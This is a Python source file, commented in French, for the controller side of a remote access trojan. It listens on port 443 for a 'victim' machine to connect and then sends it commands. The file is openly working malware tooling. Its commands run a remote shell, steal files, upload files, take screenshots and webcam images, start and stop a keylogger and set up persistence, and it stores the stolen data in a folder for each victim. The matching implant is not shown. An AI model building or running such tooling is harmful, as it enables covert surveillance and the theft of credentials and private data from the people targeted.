#!/usr/bin/python3

import platform
import socket
import json
import os
import time

# Create a global variable for the socket and client connection
s = None
target = None
ip = None
reper = os.getcwd()

desktop_path = os.path.join(os.path.expanduser("~"), "Desktop")
base_dir = os.path.join(desktop_path, "Clients")  # Dossier racine sur le bureau


def create_client_folder(client_ip):
    """
    Cree un dossier pour le client base sur son adresse IP.
    """
    client_folder = os.path.join(base_dir, client_ip)
    if not os.path.exists(client_folder):
        os.makedirs(os.path.join(client_folder, "screenshots"), exist_ok=True)
        os.makedirs(os.path.join(client_folder, "downloads"), exist_ok=True)
        os.makedirs(os.path.join(client_folder, "keylogger"), exist_ok=True)
    return client_folder



def clear_screen():
    """
    Nettoie l'ecran en fonction du systeme d'exploitation.
    """
    os.system('cls' if platform.system() == 'Windows' else 'clear')
    
    
def show_help():
    """
    Affiche une liste des commandes disponibles.
    """
    help_text = """
    Liste des commandes disponibles : 
    ---------------------------------
    cd <path>                 : Changer le repertoire sur la machine cible.
    cd                        : Afficher le repertoire courant sur la machine cible.
    (option)download <file>   : Telecharger un fichier depuis la machine cible.
    (option)upload <file>     : Envoyer un fichier vers la machine cible.
    (option)screenshot        : Capturer une capture d'ecran de la machine cible.
    (option)camera            : Capturer une image depuis la webcam de la machine cible.
    (option)keylogger start   : Demarrer l'enregistrement des touches.
    (option)keylogger stop    : Arreter et telecharger les donnees du keylogger.
    (option)persistance       : Configurer la persistance sur la machine cible.
    clear/cls         : Nettoyer l'ecran.
    help              : Afficher cette aide.
    exit/quit         : Quitter la session.
    """
    print(help_text)    
#la fonction pour etablire la connexion avec la machine vicitme
def connection():
    global s, target, ip

    # Create a new socket instance
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

    # Configure the socket
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    port = 443
    ip_address = "192.168.1.38"
    # Bind the socket to an IP address and port
    s.bind((ip_address, port))

    # Start listening for incoming connections
    s.listen(5)
    print("Listening for incoming connections...")

    # Accept an incoming connection
    target, ip = s.accept()
    print(f"Connected to {ip}")
    create_client_folder(ip[0]) #creer un dossier pour le client

#la fonction qui vas fair l'envoi des commandes vers la machine de la vicitme
def sending(command):
    # Convert the command to JSON format and send it
    json_data = json.dumps(command)
    target.send(json_data.encode())

#la fonction qui vas recever les resultats des commande executer dans la machine de la vicitme
def receive():
    json_data = ""
    while True:
        try:
            # Receive data from the target in chunks
            chunk = target.recv(4096).decode('utf-8', errors='replace')
            if not chunk:
                break
            json_data += chunk
            return json.loads(json_data)
        except json.JSONDecodeError:
            continue


#la fonction global qui possede les appelles aux fonction declarer dans le haut + possede les fonctionaliter de trojan ...
def shell():
    global reper
    try:
        client_folder = create_client_folder(ip[0])  # Dossier du client connecte
        while True:
            #un simple affichage 
            command = input(f"* Shell#{ip} ==> : ")
            
            #la commande pour quite le shell    
            if command.lower() in ["exit", "quit"]:
                sending(command)
                print("Command received to end connection.")
                break
            
            #la commande pour savoire votre emplacemment dans la machine de la victime    
            elif command.startswith("cd "):  # Gestion des commandes cd
                sending(command)
                response = receive()
                print(response)
                continue
            
            elif command.lower() in ["clear", "cls"]:
                clear_screen()
                continue

            elif command.lower() == "help":
                show_help()
                continue
            
             #la commande pour puise fair changer le repertoire dans la machine de la vicitime   
            elif command.strip() == "cd":  # Verifier le repertoire courant
                sending(command)
                response = receive()  # Recevoir le repertoire courant
                reper = response
                print(f"Current directory: {response}")
                continue
            
            elif command.strip() == "screenshot":
                sending(command)
            
                # Reception de la reponse
                response = receive()
            
                # Verifier si response est un dictionnaire
                if isinstance(response, dict):  # Si receive() retourne un dictionnaire
                    # Verifier si la capture d'ecran a reussi
                    if response.get("status") == "success":
                        try:
                            screenshot_data = response.get("data")
                            if not screenshot_data:
                                print("No screenshot data received.")
                                continue
            
                            # Chemin de sauvegarde
                            timestamp = time.strftime("%Y%m%d-%H%M%S")  # Ex : 20250101-103000
                            screenshot_path = os.path.join(client_folder, "screenshots", f"{timestamp}_ScreenShot.png")
            
                            # Sauvegarder l'image
                            with open(screenshot_path, "wb") as f:
                                f.write(bytes.fromhex(screenshot_data))
                            print(f"Screenshot saved successfully at {screenshot_path}.")
                        except Exception as e:
                            print(f"Error saving screenshot: {str(e)}")
                    else:
                        print(f"Error taking screenshot: {response.get('message')}")
                else:
                    print("Error: Received response is not a dictionary.")
                continue

            
            elif command.startswith("download "):
                # Verifier si un chemin ou un fichier a ete specifie apres "download "
                if len(command.strip()) <= len("download "):
                    print("Error: Please specify a file or directory to download.")
                    print("Usage: upload <remote_target_path>")
                    continue
            
                # Envoyer la commande
                sending(command)
                response = receive()
            
                # Verifier la reponse
                if isinstance(response, dict) and response.get("status") == "success":
                    # Extraire le nom du fichier demande
                    filename = os.path.basename(command[9:].strip())
                    filepath = os.path.join(client_folder, "downloads", filename)
            
                    # Sauvegarder le fichier dans le repertoire Downloads
                    try:
                        with open(filepath, "wb") as f:
                            f.write(bytes.fromhex(response["data"]))
                        print(f"File downloaded successfully: {filepath}")
                    except Exception as e:
                        print(f"Error saving file: {str(e)}")
                else:
                    # Si la reponse contient un message d'erreur
                    error_message = response.get("message") if isinstance(response, dict) else "Unknown error"
                    print(f"Error downloading file: {error_message}")
                continue
            
            #la commande pour puise uploader des fichier dans la machine de vicitime 
            elif command.startswith("upload "):
                try:
                    # Recuperer le chemin source (local au serveur) et le chemin cible (destination sur le client)
                    parts = command.split(" ", 2)
                    if len(parts) < 3:
                        print("Error: Please specify parametres.")
                        print("Usage: upload <local_file_path> <remote_target_path>")
                        continue

                    local_path = parts[1]  # Chemin du fichier sur le serveur
                    remote_target = parts[2]  # Chemin cible sur le client

                    # Verifier si le fichier source existe
                    if not os.path.exists(local_path):
                        print(f"File '{local_path}' does not exist.")
                        continue

                    # Lire et convertir les donnees du fichier
                    with open(local_path, "rb") as f:
                        filedata = f.read().hex()

                    # Envoyer la commande au client
                    sending(f"upload {remote_target} {filedata}")
                    response = receive()
                    print(response)
                except Exception as e:
                    print(f"Error uploading file: {str(e)}")
                continue
            
            if command.strip() == "camera":
                sending(command)  # Envoyer la commande au client
                response = receive()  # Recevoir la reponse du client
                if isinstance(response, dict) and response.get("status") == "success":
                    # Recuperer les donnees de l'image
                    image_data = bytes.fromhex(response.get("data"))
        
                    # Chemin de sauvegarde dans le dossier du client
                    image_folder = os.path.join(client_folder, "screenshots")
                    os.makedirs(image_folder, exist_ok=True)  # S'assurer que le dossier existe

                    # Nommer le fichier en fonction de l'heure pour eviter les conflits
                    image_path = os.path.join(image_folder, f"camera_image_{time.strftime('%Y%m%d_%H%M%S')}.png")
        
                    # Enregistrer l'image capturee
                    with open(image_path, "wb") as f:
                        f.write(image_data)

                    print(f"Image successfully saved at: {image_path}")
                else:
                    print(f"Failed to capture image: {response}")
                continue

            
            elif command.strip() == "keylogger start":
                # Envoi de la commande pour demarrer l'enregistrement des touches
                sending(command)
                response = receive()  # Reponse du client
                print(response)  # Afficher le message de statut
                continue
            
            elif command.strip() == "keylogger stop":
                # Envoyer la commande pour arreter l'enregistrement
                sending(command)
            
                # Attendre la reponse
                response = receive()
            
                # Verifier si la reponse est deja un dictionnaire
                if isinstance(response, dict):
                    if response.get("status"):
                        # Verifier si la reponse est reussie
                        if response.get("status") == "success":
                            # Recuperer le chemin du fichier et creer un nom unique pour le fichier de frappes
                            timestamp = time.strftime("%Y%m%d-%H%M%S")  # Format : 20250101-103000
                            keystrokes_path = os.path.join(client_folder, "keylogger", f"keystrokes_{timestamp}.txt")
            
                            # Sauvegarder le fichier de frappes recu dans le dossier approprie
                            try:
                                with open(keystrokes_path, "wb") as f:
                                    f.write(bytes.fromhex(response["data"]))  # Convertir les donnees hexadecimales en bytes et les ecrire
                                print(f"Keystrokes file saved at: {keystrokes_path}")
                            except Exception as e:
                                print(f"Error saving keystrokes file: {str(e)}")
                        else:
                            print(f"Failed to receive keystrokes file: {response.get('message')}")
                    else:
                        print("Response does not contain a 'status' field.")
                else:
                    print("Received response is not a dictionary. Please check the `receive()` function.")
            
            # Code cote serveur pour envoyer la commande persistance
            elif command.strip() == "persistance":
                sending(command)  # Envoyer la commande au client pour qu'il configure la persistance
                response = receive()  # Attendre la reponse du client (statut)
                print(response)  # Afficher si la persistance a etee configuree avec succes
                continue




            # Envoyer d'autres commandes au client
            sending(command)
            response = receive()
            print(response)

    except KeyboardInterrupt:
        print("Interruption by user!")



# le main
if __name__ == "__main__":
    try:
        connection()
        shell()
    finally:
        # Ensure the socket and connection are properly closed
        if target:
            target.close()
        if s:
            s.close()
        